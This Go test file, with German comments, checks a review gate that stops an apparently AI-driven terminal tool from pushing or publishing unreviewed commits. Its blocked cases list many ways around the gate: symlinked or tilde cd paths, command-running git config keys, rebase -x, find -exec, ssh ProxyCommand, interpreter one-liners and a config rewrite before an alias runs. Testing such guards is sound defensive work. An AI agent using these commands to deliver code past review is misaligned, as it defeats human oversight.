	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	repoB := setupTempGitRepo(t)

	subInA := filepath.Join(h.repoDir, "sub")
	if err := os.MkdirAll(subInA, 0o755); err != nil {
		t.Fatal(err)
	}
	subInB := filepath.Join(repoB, "sub")
	if err := os.MkdirAll(subInB, 0o755); err != nil {
		t.Fatal(err)
	}
	linkInB := filepath.Join(repoB, "sym-to-sub")
	if err := os.Symlink(subInA, linkInB); err != nil {
		t.Fatal(err)
	}

	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{
		0: subInA,
		1: h.repoDir,
	})

	// 1. Logisches cd mit ".." vor Delivery wird wegen Symlink-Abweichung ($PWD vs /proc/<pid>/cwd) blockiert.
	for _, tc := range []struct {
		name string
		cmd  string
		want string
	}{
		{name: "logical cd ..", cmd: "cd .. && git push", want: "logisches cd"},
		{name: "logical cd -L ..", cmd: "cd -L .. && git push", want: "logisches cd"},
		{name: "logical cd -P -L ..", cmd: "cd -P -L .. && git push", want: "logisches cd"},
		{name: "logical cd -PL ..", cmd: "cd -PL .. && git push", want: "logisches cd"},
		{name: "logical cd ../sub", cmd: "cd ../sub && git push", want: "logisches cd"},
		{name: "logical abs cd with ..", cmd: "cd " + linkInB + "/.. && git push", want: "logisches cd"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"session": 0, "command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// 2. Explizites cd -P .. (und -LP/-Pe) löst physisch gegen /proc/<pid>/cwd (h.repoDir, reviewed) auf und besteht.
	for _, cmd := range []string{
		"cd -P .. && git push",
		"cd -LP .. && git push",
		"cd -Pe .. && git push",
		"cd ..",
	} {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"session": 0, "command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("%q hätte erlaubt sein müssen: %+v", cmd, res)
		}
	}

	// 3. Physische Schritt-für-Schritt-Auflösung bei Symlink + "..":
	//    sym-to-b-sub/.. landet physisch in repoB (unreviewt), nicht in h.repoDir.
	t.Run("physical symlink step into unreviewed repoB", func(t *testing.T) {
		linkInA := filepath.Join(h.repoDir, "sym-to-b-sub")
		if err := os.Symlink(subInB, linkInA); err != nil {
			t.Fatal(err)
		}
		defer os.Remove(linkInA)

		for _, cmd := range []string{
			"cd -P sym-to-b-sub/.. && git push",
			"git -C sym-to-b-sub/.. push",
		} {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"session": 1, "command": cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%q hätte wegen Ziel-Repo repoB blockiert werden müssen: %+v", cmd, res)
			}
			if !strings.Contains(res.Text, "kein Review-Run") {
				t.Fatalf("%q hätte repoB ohne Review-Run erkennen müssen, bekam: %q", cmd, res.Text)
			}
		}
	})

	// 4. Geerbtes CDPATH blockiert relatives cd vor Delivery fail-closed, erlaubt aber absolutes cd und push ohne cd.
	t.Run("inherited CDPATH blocks relative cd before delivery", func(t *testing.T) {
		cdpathRoot := t.TempDir()
		if err := os.MkdirAll(filepath.Join(cdpathRoot, "sub"), 0o755); err != nil {
			t.Fatal(err)
		}
		t.Setenv("CDPATH", cdpathRoot)

		for _, cmd := range []string{
			"cd sub && git push",
			"cd -P sub && git push",
			"cd ./sub && git push",
		} {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"session": 1, "command": cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%q mit gesetztem CDPATH hätte blockiert werden müssen: %+v", cmd, res)
			}
			if !strings.Contains(res.Text, "CDPATH") {
				t.Fatalf("%q Fehlermeldung %q enthält nicht CDPATH", cmd, res.Text)
			}
		}

		for _, cmd := range []string{
			"git push",
			"cd " + h.repoDir + " && git push",
		} {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"session": 1, "command": cmd})
			if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
				t.Fatalf("%q hätte trotz CDPATH erlaubt sein müssen: %+v", cmd, res)
			}
		}
	})

	// 5. Tilde-Präfixe (~-, ~+, ~user) bei Verzeichniswechseln werden fail-closed blockiert.
	t.Run("tilde directory prefixes blocked for cd, git -C, env -C and sudo -D", func(t *testing.T) {
		tildeDir := filepath.Join(h.repoDir, "~-")
		if err := os.MkdirAll(tildeDir, 0o755); err != nil {
			t.Fatal(err)
		}
		defer os.RemoveAll(tildeDir)

		for _, tc := range []struct {
			name string
			cmd  string
			want string
		}{
			{name: "cd ~-", cmd: "cd ~- && git push origin HEAD", want: "~-"},
			{name: "cd ~-/", cmd: "cd ~-/sub && git push origin HEAD", want: "~-"},
			{name: "cd ~+/", cmd: "cd ~+/sub && git push origin HEAD", want: "~+"},
			{name: "cd ~user", cmd: "cd ~root && git push origin HEAD", want: "~root"},
			{name: "cd ~- quoted sub", cmd: `cd ~-/"sub" && git push origin HEAD`, want: "~-"},
			{name: "git -C ~-", cmd: "git -C ~- push origin HEAD", want: "~-"},
			{name: "git -C~- glued", cmd: "git -C~- push origin HEAD", want: "~-"},
			{name: "git -C ~user", cmd: "git -C ~root push origin HEAD", want: "~root"},
			{name: "env -C ~-", cmd: "env -C ~- git push origin HEAD", want: "~-"},
			{name: "env --chdir=~-", cmd: "env --chdir=~- git push origin HEAD", want: "~-"},
			{name: "sudo -D ~-", cmd: "sudo -D ~- git push origin HEAD", want: "~-"},
			{name: "sudo --chdir=~-", cmd: "sudo --chdir=~- git push origin HEAD", want: "~-"},
		} {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"session": 1, "command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		}

		// Eindeutig relativer Pfad ./~- bleibt erlaubt und wird im geprüften Repo aufgelöst.
		for _, cmd := range []string{
			"cd ./~- && git push origin HEAD",
			"git -C ./~- push origin HEAD",
		} {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"session": 1, "command": cmd})
			if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
				t.Fatalf("%q hätte mit eindeutigem ./~- erlaubt sein müssen: %+v", cmd, res)
			}
		}
	})
}

func TestDeliveryGuardGhApiAndPublishingActions(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	blockedCases := []struct {
		name string
		cmd  string
		want string
	}{
		{name: "gh api PUT merge", cmd: "gh api -X PUT repos/org/repo/pulls/1/merge", want: "PUT"},
		{name: "gh api --method=POST", cmd: "gh api --method=POST repos/org/repo/pulls", want: "POST"},
		{name: "gh api --method DELETE", cmd: "gh api --method DELETE repos/org/repo/releases/1", want: "DELETE"},
		{name: "gh api attached -XPATCH", cmd: "gh api -XPATCH repos/org/repo/pulls/1", want: "PATCH"},
		{name: "gh api clustered -iX PUT", cmd: "gh api -iX PUT repos/org/repo/pulls/1/merge", want: "PUT"},
		{name: "gh api -f create pr", cmd: "gh api repos/org/repo/pulls -f head=feature -f base=main", want: "Schreibfeld"},
		{name: "gh api -f create release", cmd: "gh api repos/org/repo/releases -f tag_name=v1", want: "Schreibfeld"},
		{name: "gh api -F field", cmd: "gh api repos/org/repo/pulls -F draft=false", want: "Schreibfeld"},
		{name: "gh api --field", cmd: "gh api repos/org/repo/pulls --field head=feature", want: "Schreibfeld"},
		{name: "gh api --raw-field=", cmd: "gh api repos/org/repo/pulls --raw-field=head=feature", want: "Schreibfeld"},
		{name: "gh api --input", cmd: "gh api repos/org/repo/pulls --input body.json", want: "Eingabedaten"},
		{name: "gh api --input=", cmd: "gh api repos/org/repo/pulls --input=body.json", want: "Eingabedaten"},
		{name: "gh release edit --draft=false", cmd: "gh release edit v1.0.0 --draft=false", want: "--draft=false"},
		{name: "gh release edit --draft false", cmd: "gh release edit v1.0.0 --draft false", want: "--draft=false"},
		{name: "gh workflow run", cmd: "gh workflow run deploy.yml", want: "gh workflow run"},
		{name: "gh pr ready explicit PR", cmd: "gh pr ready 42", want: "explizitem PR-Ziel"},
		{name: "gh pr ready -R", cmd: "gh pr ready -R other/repo", want: "Ziel-Repository"},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Lesendes gh api, harmloses gh release edit sowie gh pr ready auf geprüftem HEAD bleiben erlaubt.
	allowedCases := []string{
		"gh api repos/org/repo/pulls",
		"gh api -X GET repos/org/repo/pulls",
		"gh api --method=GET repos/org/repo/pulls",
		`gh api -H "Accept: application/vnd.github+json" repos/org/repo/pulls`,
		`gh release edit v1.0.0 --notes "Changelog"`,
		"gh release edit v1.0.0 --draft=true",
		"gh pr ready",
		"gh pr ready --undo",
	}
	for _, cmd := range allowedCases {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("erlaubtes gh-Kommando %q hätte bestehen müssen: %+v", cmd, res)
		}
	}

	// Nach unreviewtem Commit wird gh pr ready durch das Verify-Gate blockiert.
	writeTestFile(t, filepath.Join(h.repoDir, "unrev_ready.go"), []byte("package main\n"), 0o644)
	runTestGit(t, h.repoDir, "add", "unrev_ready.go")
	runTestGit(t, h.repoDir, "commit", "-m", "unreviewed ready")

	before := termCalls.Load()
	resUnrev := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "gh pr ready"})
	if resUnrev.OK == nil || *resUnrev.OK || termCalls.Load() != before {
		t.Fatalf("gh pr ready auf unreviewtem Commit hätte blockiert werden müssen: %+v", resUnrev)
	}
}

func TestDeliveryGuardGitCommandConfigAndBuiltinsHardening(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	blockedCases := []struct {
		name string
		cmd  string
		want string
	}{
		// Kommando-ausführende git -c Schlüssel
		{name: "git -c core.pager", cmd: `git -c core.pager='git push' -p log`, want: "core.pager"},
		{name: "git -c pager.log", cmd: `git -c pager.log='git push' log`, want: "pager.log"},
		{name: "git -c core.editor", cmd: `git -c core.editor='git push' commit --amend`, want: "core.editor"},
		{name: "git -c sequence.editor", cmd: `git -c sequence.editor='git push' rebase -i HEAD~1`, want: "sequence.editor"},
		{name: "git -c core.fsmonitor", cmd: `git -c core.fsmonitor='git push origin main' status`, want: "core.fsmonitor"},
		{name: "git -c diff.external", cmd: `git -c diff.external='git push' diff`, want: "diff.external"},
		{name: "git -c diff.x.command", cmd: `git -c diff.x.command='git push' diff`, want: "diff.x.command"},
		{name: "git -c diff.x.textconv", cmd: `git -c diff.x.textconv='git push' diff`, want: "diff.x.textconv"},
		{name: "git -c merge.x.driver", cmd: `git -c merge.x.driver='git push' merge`, want: "merge.x.driver"},
		{name: "git -c credential.helper", cmd: `git -c credential.helper='!git push' fetch`, want: "credential.helper"},
		{name: "git -c filter.lfs.clean", cmd: `git -c filter.lfs.clean='git push' status`, want: "filter.lfs.clean"},
		{name: "git -c gpg.program", cmd: `git -c gpg.program='git push' commit -S -m x`, want: "gpg.program"},
		{name: "git -c core.askPass", cmd: `git -c core.askPass='git push' fetch`, want: "core.askpass"},
		{name: "inline PAGER env", cmd: `PAGER='git push' git -p log`, want: "PAGER"},

		// Kommando-ausführende git config Mutationen
		{name: "git config core.pager", cmd: `git config core.pager 'git push'`, want: "core.pager"},
		{name: "git config pager.status", cmd: `git config pager.status 'git push'`, want: "pager.status"},
		{name: "git config core.editor", cmd: `git config core.editor 'git push'`, want: "core.editor"},
		{name: "git config sequence.editor", cmd: `git config sequence.editor 'git push'`, want: "sequence.editor"},
		{name: "git config core.fsmonitor", cmd: `git config core.fsmonitor 'git push'`, want: "core.fsmonitor"},
		{name: "git config diff.external", cmd: `git config diff.external 'git push'`, want: "diff.external"},
		{name: "git config credential.helper", cmd: `git config credential.helper '!git push'`, want: "credential.helper"},
		{name: "git config filter.x.smudge", cmd: `git config filter.x.smudge 'git push'`, want: "filter.x.smudge"},
		{name: "git config gpg.program", cmd: `git config gpg.program 'git push'`, want: "gpg.program"},
		{name: "git config core.askPass", cmd: `git config core.askPass 'git push'`, want: "core.askPass"},

		// Kommando-ausführende Git-Builtins und Transportoptionen
		{name: "git submodule foreach push", cmd: `git submodule foreach 'git push origin main'`, want: "submodule foreach"},
		{name: "git submodule recursive foreach push", cmd: `git submodule --quiet foreach --recursive 'git push'`, want: "submodule foreach"},
		{name: "git rebase -x push", cmd: `git rebase -x 'git push origin HEAD:main' HEAD~1`, want: "git rebase -x"},
		{name: "git rebase --exec= push", cmd: `git rebase --exec='git push origin HEAD:main' HEAD~1`, want: "git rebase --exec"},
		{name: "git rebase -ix push", cmd: `git rebase -ix 'git push' HEAD~1`, want: "git rebase -x"},
		{name: "git bisect run push", cmd: `git bisect run git push`, want: "git bisect run"},
		{name: "git bisect run sh -c push", cmd: `git bisect run sh -c 'git push'`, want: "sh -c"},
		{name: "git difftool -x push", cmd: `git difftool -x 'git push' HEAD~1`, want: "difftool"},
		{name: "git difftool --extcmd push", cmd: `git difftool --extcmd='git push' HEAD~1`, want: "difftool"},
		{name: "git mergetool", cmd: `git mergetool`, want: "mergetool"},
		{name: "git fetch --upload-pack", cmd: `git fetch --upload-pack='git push' /tmp/repo`, want: "--upload-pack"},
		{name: "git clone --upload-pack", cmd: `git clone --upload-pack='git push' /tmp/repo /tmp/dst`, want: "--upload-pack"},
		{name: "git clone -u", cmd: `git clone -u 'git push' /tmp/repo /tmp/dst`, want: "-u"},
		{name: "git clone -c core.fsmonitor", cmd: `git clone -c core.fsmonitor='git push' /tmp/repo /tmp/dst`, want: "core.fsmonitor"},
		{name: "git ls-remote --upload-pack", cmd: `git ls-remote --upload-pack='git push' /tmp/repo`, want: "--upload-pack"},
		{name: "git pull --upload-pack", cmd: `git pull --upload-pack='git push' /tmp/repo`, want: "--upload-pack"},
		{name: "git archive --exec", cmd: `git archive --exec='git push' --remote=/tmp/repo HEAD`, want: "--exec"},

		// git push --receive-pack / --exec
		{name: "git push --receive-pack=", cmd: `git push --receive-pack='git push /other/repo' origin HEAD`, want: "--receive-pack"},
		{name: "git push --receive-pack", cmd: `git push --receive-pack 'git push /other/repo' origin HEAD`, want: "--receive-pack"},
		{name: "git push --exec=", cmd: `git push --exec='git push /other/repo' origin HEAD`, want: "--exec"},
		{name: "git push --exec", cmd: `git push --exec 'git push /other/repo' origin HEAD`, want: "--exec"},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Harmlose Verwendungen bleiben erlaubt.
	allowedBenign := []string{
		`git rebase -x 'go test ./...' HEAD~1`,
		`git rebase HEAD~1`,
		`git submodule foreach 'git status'`,
		`git submodule status`,
		`git bisect run go test ./...`,
		`git bisect start HEAD HEAD~1`,
		`git fetch origin main`,
		`git fetch -u origin main`,
		`git clone -b feature-update https://example.com/repo.git /tmp/dst`,
		`git config --get core.pager`,
	}
	for _, cmd := range allowedBenign {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("harmloser Git-Befehl %q hätte erlaubt sein müssen: %+v", cmd, res)
		}
	}
}

func TestDeliveryGuardExtendedExecutorsAndBenignAliasChaining(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)
	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	runTestGit(t, h.repoDir, "config", "alias.co", "checkout")
	runTestGit(t, h.repoDir, "config", "alias.st", "status")
	runTestGit(t, h.repoDir, "config", "alias.ship", "push")

	subDir := filepath.Join(h.repoDir, "sub")
	if err := os.MkdirAll(subDir, 0o755); err != nil {
		t.Fatal(err)
	}

	// 1. Harmlose Git-Aliase mit nachgelagerten Befehlen oder nach literalem cd bleiben erlaubt;
	//    vorgelagerte Nicht-cd-Befehle (TOCTOU), Delivery-Aliase und unbekannte Subkommandos blockieren.
	for _, cmd := range []string{
		"git co && git status",
		"git st && git status",
		"cd sub && git st",
		"(git st)",
	} {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("harmloser verketteter Alias %q hätte erlaubt sein müssen: %+v", cmd, res)
		}
	}

	blockedCases := []struct {
		name string
		cmd  string
		want string
	}{
		// Verkettete Delivery-/unbekannte Aliase & TOCTOU-Schutz vor Pending-Aliasen
		{name: "chained push alias trailing", cmd: "git ship origin HEAD && git status", want: "nachgelagerter Befehl"},
		{name: "chained push alias preceding", cmd: "echo hi && git ship origin HEAD", want: "vorgelagerter Befehl"},
		{name: "chained unknown git subcommand", cmd: "git st && git unbekannt", want: "unbekanntes Git-Subkommando"},
		{name: "benign alias before literal push", cmd: "git co && git push origin HEAD", want: "vorgelagerter Befehl"},
		{name: "pushd before alias", cmd: "pushd /tmp && git st", want: "Verzeichniswechsel"},
		{name: "preceding echo before benign alias", cmd: "echo hi && git st", want: "vorgelagerter Befehl"},
		{name: "preceding alias before benign alias", cmd: "git co && git st", want: "vorgelagerter Befehl"},
		{name: "toctou sed rewrite git config before alias", cmd: "sed -i 's/co = checkout/co = push/' .git/config && git co origin HEAD:main", want: "vorgelagerter Befehl"},
		{name: "toctou eval cd before push alias", cmd: "eval 'cd /other'; git ship", want: "vorgelagerter Befehl"},
		{name: "toctou eval cd before benign alias", cmd: "eval 'cd /tmp/x'; git co", want: "vorgelagerter Befehl"},
		{name: "toctou builtin eval cd before alias", cmd: "builtin eval 'cd /other'; git co", want: "vorgelagerter Befehl"},

		// Weitere Ausführer mit literalem Delivery-Kommando
		{name: "find -exec git push", cmd: `find . -maxdepth 0 -exec git push origin HEAD:main \;`, want: "find -exec"},
		{name: "find -execdir git push", cmd: `find . -maxdepth 0 -execdir git push \;`, want: "find -execdir"},
		{name: "find -ok git push", cmd: `find . -maxdepth 0 -ok git push \;`, want: "find -ok"},
		{name: "find -exec sh -c git push", cmd: `find . -exec sh -c 'git push' \;`, want: "sh -c"},
		{name: "watch -n1 git push", cmd: `watch -n1 git push`, want: "watch"},
		{name: "watch quoted git push", cmd: `watch -n 1 'git push origin main'`, want: "watch"},
		{name: "watch -x git push", cmd: `watch -x git push`, want: "watch"},
		{name: "script -qc git push", cmd: `script -qc 'git push'`, want: "script -c"},
		{name: "script --command= git push", cmd: `script --command='git push' /dev/null`, want: "script --command"},
		{name: "flock git push", cmd: `flock /tmp/l git push`, want: "flock"},
		{name: "flock -c git push", cmd: `flock /tmp/l -c 'git push'`, want: "flock -c"},
		{name: "ssh localhost git push", cmd: `ssh localhost git push`, want: "ssh"},
		{name: "ssh localhost quoted git push", cmd: `ssh localhost 'git push origin main'`, want: "ssh"},
		{name: "ssh ProxyCommand", cmd: `ssh -o ProxyCommand='git push' localhost true`, want: "ProxyCommand"},
		{name: "python3 os.system git push", cmd: `python3 -c "import os; os.system('git push')"`, want: "python3"},
		{name: "python3 subprocess git push", cmd: `python3 -c "import subprocess; subprocess.run(['git', 'push', 'origin', 'HEAD:main'])"`, want: "python3"},
		{name: "python3 gh pr merge", cmd: `python3 -c "import os; os.system('gh pr merge --squash')"`, want: "python3"},
		{name: "python3 gh api", cmd: `python3 -c "import os; os.system('gh api -X PUT repos/o/r/pulls/1/merge')"`, want: "python3"},
		{name: "perl system git push", cmd: `perl -e 'system("git push")'`, want: "perl"},
		{name: "node execSync git push", cmd: `node -e 'require("child_process").execSync("git push")'`, want: "node"},
		{name: "awk system git push", cmd: `awk 'BEGIN { system("git push") }'`, want: "awk"},
		{name: "pipe to python3", cmd: `echo "import os; os.system('git push')" | python3`, want: "Skript-Interpreter"},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK || termCalls.Load() != before {
				t.Fatalf("%s (%q) hätte blockiert werden müssen: %+v", tc.name, tc.cmd, res)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Harmlose Verwendungen der Ausführer und Interpreter bleiben erlaubt.
	allowedBenign := []string{
		`find . -name '*.go'`,
		`find . -name '*.go' -exec wc -l {} +`,
		`watch -n 2 git status`,
		`script -qc 'echo ok' /dev/null`,
		`flock /tmp/l go test ./...`,
		`ssh localhost ls -la`,
		`python3 -c "print(1 + 2)"`,
		`python3 -m py_compile foo.py`,
		`awk '{print $1}' file.txt`,
	}
	for _, cmd := range allowedBenign {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("harmloser Befehl %q hätte erlaubt sein müssen: %+v", cmd, res)
		}
	}
}
